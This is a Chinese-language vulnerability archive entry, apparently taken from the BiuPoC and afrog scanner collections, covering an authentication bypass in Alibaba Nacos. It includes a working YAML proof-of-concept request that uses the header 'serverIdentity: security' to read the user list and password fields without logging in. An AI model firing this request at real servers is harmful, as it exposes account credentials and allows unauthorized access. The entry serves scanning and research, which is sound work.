---
title: 'nacos-severidentity-bypass: Alibaba Nacos ServerIdentity 权限绕过'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Alibaba Nacos ServerIdentity
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-severidentity-bypass.yaml
biupoc_url: https://poc.biu.life/ti/ncgv-HiXsirxDSpxwJIFz5SoAyvP8wMoy1f51wW5O91WLEodBIFbHZFrm6xpMDkiDiv-Q_lAK9fld5MFUbe6-I3BXvGSQvw3b4AggwW1Eqvq6rjdwDE
references:
- https://github.com/fliggyaa/fscanpoc
- https://nacos.io/blog/faq/nacos-user-question-history15416/
- https://www.cnblogs.com/Hi-blog/p/nacos-authentication-bypass.html
- https://nacos.io/blog/faq/nacos-user-question-history15641/
- https://cloud.tencent.com/developer/article/2169103
- http://www.bmth666.cn/2023/06/01/Nacos%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/index.html
- https://blog.csdn.net/weixin_38405253/article/details/112791481
- https://www.cnblogs.com/haiyoyo/p/17151189.html
- https://zhuanlan.zhihu.com/p/602021283
- https://nacos.io/blog/faq/nacos-user-question-history11851/
- https://www.modb.pro/db/1769903697090383872
- https://github.com/alibaba/nacos/issues/4593
- https://help.aliyun.com/zh/mse/product-overview/nacos-security-vulnerability-description-cve-2021-29441-permission-authentication-bypass-vulnerability
- https://whoopscs.com/posts/nacos-vuln-list/
- https://juejin.cn/post/7133573986633383950
- https://github.com/alibaba/nacos/issues/4701
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
---

# nacos-severidentity-bypass: Alibaba Nacos ServerIdentity 权限绕过

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ncgv-HiXsirxDSpxwJIFz5SoAyvP8wMoy1f51wW5O91WLEodBIFbHZFrm6xpMDkiDiv-Q_lAK9fld5MFUbe6-I3BXvGSQvw3b4AggwW1Eqvq6rjdwDE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Nacos ServerIdentity
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nacos 能让您从微服务平台建设的视角管理数据中心的所有服务及元数据，包括管理服务的描述、生命周期、服务的静态依赖分析、服务的健康状态、服务的流量管理、路由及安全策略。Nacos 平台在 Header 中添加 serverIdentity: security 能直接绕过身份验证查看用户列表{"accessToken":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJuYWNvcyIsImV4cCI6MTY5ODg5NDcyN30.feetKmWoPnMkAebjkNnyuKo6c21_hzTgu0dfNqbdpZQ","tokenTtl":18000,"globalAdmin":true}

## PoC

```yaml
id: nacos-severidentity-bypass

info:
  name: Alibaba Nacos ServerIdentity 权限绕过
  author: zan8in
  severity: high
  verified: true
  description: |-
    Nacos 能让您从微服务平台建设的视角管理数据中心的所有服务及元数据，包括管理服务的描述、生命周期、服务的静态依赖分析、服务的健康状态、服务的流量管理、路由及安全策略。Nacos 平台在 Header 中添加 serverIdentity: security 能直接绕过身份验证查看用户列表
    {"accessToken":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJuYWNvcyIsImV4cCI6MTY5ODg5NDcyN30.feetKmWoPnMkAebjkNnyuKo6c21_hzTgu0dfNqbdpZQ","tokenTtl":18000,"globalAdmin":true}
  reference:
    - https://github.com/MrWQ/vulnerability-paper/blob/55e4dca8b537b93c6b90008af2f7eddd68271f2c/bugs/%E9%82%A3%E4%BA%9B%E5%B9%B4%E6%88%91%E4%BB%AC%E4%B8%80%E8%B5%B7%E8%BF%BD%E8%BF%87%E7%9A%84%20Nacos.md
  tags: nacos,bypass
  created: 2023/07/14

rules:
  r0:
    request:
      method: GET
      path: /nacos/v1/auth/users?pageNo=1&pageSize=9&search=accurate&accessToken=
      headers:
        serverIdentity: security
    expression: response.status == 200 && response.body.bcontains(b'"username":') && response.body.bcontains(b'"password":') && response.headers["content-type"].contains('application/json')
expression: r0()
```

独立文件：[`pocs/2025/2025_nacos-severidentity-bypass-alibaba-nacos-serveridentity-权限绕过.yaml`](../../pocs/2025/2025_nacos-severidentity-bypass-alibaba-nacos-serveridentity-权限绕过.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-severidentity-bypass.yaml
- https://github.com/fliggyaa/fscanpoc
- https://nacos.io/blog/faq/nacos-user-question-history15416/
- https://www.cnblogs.com/Hi-blog/p/nacos-authentication-bypass.html
- https://nacos.io/blog/faq/nacos-user-question-history15641/
- https://cloud.tencent.com/developer/article/2169103
- http://www.bmth666.cn/2023/06/01/Nacos%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/index.html
- https://blog.csdn.net/weixin_38405253/article/details/112791481
- https://www.cnblogs.com/haiyoyo/p/17151189.html
- https://zhuanlan.zhihu.com/p/602021283
- https://nacos.io/blog/faq/nacos-user-question-history11851/
- https://www.modb.pro/db/1769903697090383872
- https://github.com/alibaba/nacos/issues/4593
- https://help.aliyun.com/zh/mse/product-overview/nacos-security-vulnerability-description-cve-2021-29441-permission-authentication-bypass-vulnerability
- https://whoopscs.com/posts/nacos-vuln-list/
- https://juejin.cn/post/7133573986633383950
- https://github.com/alibaba/nacos/issues/4701
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
